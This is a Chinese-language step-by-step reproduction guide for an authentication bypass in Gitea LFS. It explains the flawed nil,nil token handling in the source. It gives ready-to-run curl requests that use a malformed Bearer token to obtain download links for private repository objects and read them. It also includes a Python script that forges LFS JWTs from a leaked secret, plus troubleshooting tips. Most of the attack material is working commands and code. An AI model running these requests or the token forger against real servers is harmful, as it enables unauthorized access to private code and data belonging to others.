# Gitea LFS 私有仓鉴权绕过（畸形 Bearer）复现手册

## 一、原理（源码级）
`services/lfs/server.go`：

```go
func handleLFSToken(ctx *context.Context, tokenString string) (*jwt.Token, error) {
    token, err := jwt.ParseWithClaims(tokenString, &lfsAuthenticateClaims{}, ...)
    if err != nil {
        return nil, nil          // ← 解析失败返回 nil,nil（缺陷点）
    }
    ...
}
```

`authenticate`：

```go
token, err := handleLFSToken(ctx, tokenString)
if err != nil {               // 只判 err，nil,nil 被判为"通过"
    ...
}
if token == nil {
    ctx.User = nil            // 用户为空
    return true               // 仍然返回已认证
}
```

`getAuthenticatedRepository` 之后只按路径找仓库，不再用 `ctx.User` 复查
`repo.IsPrivate` 下的读权限 → 私有仓 LFS 面整体失守。

同一 `return nil, nil` 在 1.15.9 / 1.16.4 / 1.17.0 源码中仍在，故影响面不限于 1.15.7。

## 二、前置条件
1. Gitea 1.15.x–1.17.x，`[lfs] ENABLED = true`（默认开）；
2. 目标存在私有仓且仓内有 LFS 对象（否则没有 objects 可取）；
3. 知道 `<owner>/<repo>` 与一个 `oid`（sha256 of content）+ 其字节长度；
   oid 可从泄露的 `.git/lfs/objects` 目录名、`lfsconfig`、或对公开仓先跑一遍取得同格式；
4. 可选：泄露的 `[lfs] JWT_SECRET`（app.ini / 配置包 / 对象桶）用于离线伪造。

## 三、步骤

### 0) 指纹
```bash
curl -s --noproxy '*' http://<HOST>:<PORT>/api/v1/version
# {"version":"1.15.7"}
```

### 1) 基线与对照（缺一不可）
```bash
# 匿名
curl -sS --noproxy '*' -i -X POST \
  'http://<HOST>:<PORT>/<owner>/<repo>.git/info/lfs/objects/batch' \
  -H 'Accept: application/vnd.git-lfs+json' \
  -H 'Content-Type: application/vnd.git-lfs+json' \
  -H 'User-Agent: git-lfs/3.0.2' \
  -d '{"operation":"download","transfers":["basic"],"objects":[{"oid":"<OID>","size":<SIZE>}]}'
# 期望：HTTP/1.1 401  {"Message":"Unauthorized"}
```

### 2) 畸形令牌 → 拿到 download href
同一请求仅追加：
```
Authorization: Bearer aaa.bbb.ccc
```
期望：
```json
HTTP/1.1 200
{"objects":[{"oid":"<OID>","size":16,
  "actions":{"download":{"href":"http://<HOST>:<PORT>/<owner>/<repo>.git/info/lfs/objects/<OID>",
             "header":{"Authorization":"Bearer aaa.bbb.ccc"}}}}]}
```
把 `operation` 换成 `upload` 会同样返回 upload 动作（说明写面也失守，**不要真 PUT**）。

### 3) 真读对象字节（判定成立的必要一步）
```bash
curl -sS --noproxy '*' \
  'http://<HOST>:<PORT>/<owner>/<repo>.git/info/lfs/objects/<OID>' \
  -H 'Accept: application/vnd.git-lfs+json' \
  -H 'Authorization: Bearer aaa.bbb.ccc' | tee obj.bin | xxd | head
# 期望 200 + 真实内容；同 URL 去掉 Authorization 应 401
# 自校验：sha256sum obj.bin == OID
```

### 4) 泄露密钥验活 / 离线伪造（可选）
`app.ini` 里 `[lfs] JWT_SECRET` 是 base64url(32B)：
```python
import base64, hmac, hashlib, json, time, urllib.request

def b64u(b):  return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def unb64u(s): return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))

SECRET = unb64u(open('lfs_jwt_secret.b64').read().strip())   # 32 字节

def forge(repo_id, user_id=1, ttl=3600):
    now = int(time.time())
    h = b64u(b'{"alg":"HS256","typ":"JWT"}')
    p = b64u(json.dumps({"RepoID": repo_id, "Op": "download",
                         "UserID": user_id, "exp": now+ttl, "nbf": now},
                        separators=(',', ':')).encode())
    s = b64u(hmac.new(SECRET, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{s}"

tok = forge(3547)   # 目标私有仓的真实 repo id
# POST /zada/go-pay.git/info/lfs/objects/batch  Authorization: Bearer <tok>
# → 200；把 RepoID 改成 99999 → 401（证明签名被接受、密钥有效，而非再次走了畸形分支）
```

## 四、判据汇总
- 匿名 401 vs 畸形令牌 200 且返回 `actions.download` → 鉴权绕过成立；
- GET 对象 200 且 sha256(body)==oid → 跨租户机密性影响成立；
- upload 分支同样 200 → 完整性影响（只需证明授权，不必真写）；
- 伪造令牌「正确 RepoID 200 / 错误 RepoID 401」→ 泄露密钥仍有效、签名校验正常，可长期复用。

## 五、常见失败原因
1. 仓里没有该 LFS 对象：objects 返回 `error:{code:404}`，不是漏洞不成立；
2. `size` 与真实字节数不一致 → 400（拿不到 href）；
3. 缺 `Accept`/`Content-Type: application/vnd.git-lfs+json` → 404/415；
4. 目标已升级到修复合入版本（1.20+）→ 仍 401；
5. 有系统代理/TUN 时拿到代理页假 200 —— 一律 `--noproxy '*'` 或 urllib `ProxyHandler({})`；
6. JWT_SECRET 是 base64**url**，直接 base64.b64decode 会因 `-_` 报错；
7. 伪造时 `Op` 必须与请求的 operation 一致（download/upload），`nbf` 超前会 401。